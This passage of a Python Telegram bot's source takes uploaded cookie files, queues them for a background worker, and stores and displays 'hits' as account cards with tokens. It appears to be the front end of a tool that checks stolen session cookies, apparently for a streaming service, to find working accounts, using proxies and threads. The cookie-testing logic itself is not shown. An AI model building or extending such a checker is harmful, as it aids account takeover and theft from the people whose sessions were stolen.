        await ctx.bot.send_message(query.message.chat_id, account_card(row), parse_mode=ParseMode.HTML,
                                   reply_markup=account_buttons(row["nft_token"]),
                                   link_preview_options=LinkPreviewOptions(is_disabled=True))


async def on_document(update, ctx) -> None:
    if not authorized(update):
        await update.message.reply_text("Not authorised.")
        return
    doc = update.message.document
    if not doc:
        return
    name = doc.file_name or "upload"
    ext = os.path.splitext(name)[1].lower()
    if ext not in COOKIE_EXTS + (".zip",):
        await update.message.reply_text("Only .txt, .json or .zip.")
        return
    if doc.file_size and doc.file_size > MAX_UPLOAD_MB * 1024 * 1024:
        await update.message.reply_text(f"Too big — {MAX_UPLOAD_MB} MB max.")
        return
    if JOB_QUEUE.qsize() >= MAX_QUEUE:
        await update.message.reply_text("Queue full.")
        return

    job_id = uuid.uuid4().hex
    job_dir = os.path.abspath(os.path.join(JOBS_DIR, job_id))
    os.makedirs(job_dir, exist_ok=True)
    dest = os.path.join(job_dir, re.sub(r"[^\w.\-]+", "_", name))

    await update.message.chat.send_action("upload_document")
    tg_file = await doc.get_file()
    await tg_file.download_to_drive(dest)

    job = {"id": job_id, "user_id": update.effective_user.id, "chat_id": update.effective_chat.id,
           "path": dest, "ext": ext, "files": 1, "state": "queued", "created": time.time(), "cancelled": False}
    with JOBS_LOCK:
        JOBS[job_id] = job
    JOB_QUEUE.put(job)
    await update.message.reply_text(f"Queued <code>{esc(name)}</code> — position {JOB_QUEUE.qsize()}.",
                                    parse_mode=ParseMode.HTML)


async def post_init(app) -> None:
    global APP, LOOP, BASE_CONFIG, WORKER, WORKER_STARTED
    APP, LOOP = app, asyncio.get_running_loop()
    BASE_CONFIG = load_config()[0]
    os.makedirs(JOBS_DIR, exist_ok=True)
    init_store()
    await app.bot.set_my_commands([BotCommand(c, d) for c, d in COMMANDS])
    me = await app.bot.get_me()
    log.info("running as @%s — direct=%s tz=%s", me.username, PROXY_MODE == "off", os.environ.get("TZ"))
    if not WORKER_STARTED:
        WORKER = threading.Thread(target=worker_loop, name="nf-worker", daemon=True)
        WORKER.start()
        threading.Thread(target=janitor_loop, name="nf-janitor", daemon=True).start()
        WORKER_STARTED = True


def start_health_server() -> None:
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            total = db_one("SELECT COUNT(*) c FROM hits")
            body = json.dumps({"ok": True, "uptime_s": int(time.time() - STARTED_AT),
                               "queue": JOB_QUEUE.qsize(), "stored": total["c"] if total else 0,
                               "worker": bool(WORKER and WORKER.is_alive())}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *_a):
            pass

    def serve():
        try:
            HTTPServer(("0.0.0.0", int(PORT)), Handler).serve_forever()
        except Exception as exc:
            log.error("health failed: %s", exc)

    threading.Thread(target=serve, name="health", daemon=True).start()


def preflight() -> None:
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN empty.")
    if not re.fullmatch(r"\d+:[A-Za-z0-9_-]{30,}", BOT_TOKEN):
        raise SystemExit("BOT_TOKEN malformed.")
    try:
        me = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getMe", timeout=15).json()
    except Exception as exc:
        raise SystemExit(f"getMe failed: {exc}")
    if not me.get("ok"):
        raise SystemExit(f"token rejected: {me.get('description')}")
    log.info("preflight ok — @%s", me["result"]["username"])


def build_app():
    app = (ApplicationBuilder().token(BOT_TOKEN).post_init(post_init).concurrent_updates(True)
           .read_timeout(30).write_timeout(30).connect_timeout(15).pool_timeout(5).build())
    for name, handler in (("start", cmd_start), ("help", cmd_help), ("hits", cmd_hits),
                          ("ping", cmd_ping), ("selftest", cmd_selftest), ("status", cmd_status),
                          ("cancel", cmd_cancel), ("id", cmd_id), ("check", cmd_check)):
        app.add_handler(CommandHandler(name, handler))
    app.add_handler(CallbackQueryHandler(cb_hits, pattern=r"^h:"))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    return app


def bot_main() -> None:
    os.environ.setdefault("TZ", "Asia/Singapore")
    try:
        time.tzset()
    except Exception:
        pass
    log.info("boot threads=%s proxy=%s tz=%s", THREADS, PROXY_MODE, os.environ.get("TZ"))
    preflight()
    start_health_server()
    attempt = 0
    while True:
        attempt += 1
        try:
            build_app().run_polling(allowed_updates=["message", "callback_query"], drop_pending_updates=True)
            return
        except KeyboardInterrupt:
            return
        except Exception:
            log.exception("polling crashed (%s/%s)", attempt, MAX_RESTARTS)
            if attempt >= MAX_RESTARTS:
                raise
            time.sleep(min(60, 5 * attempt))


if __name__ == "__main__":
    bot_main()
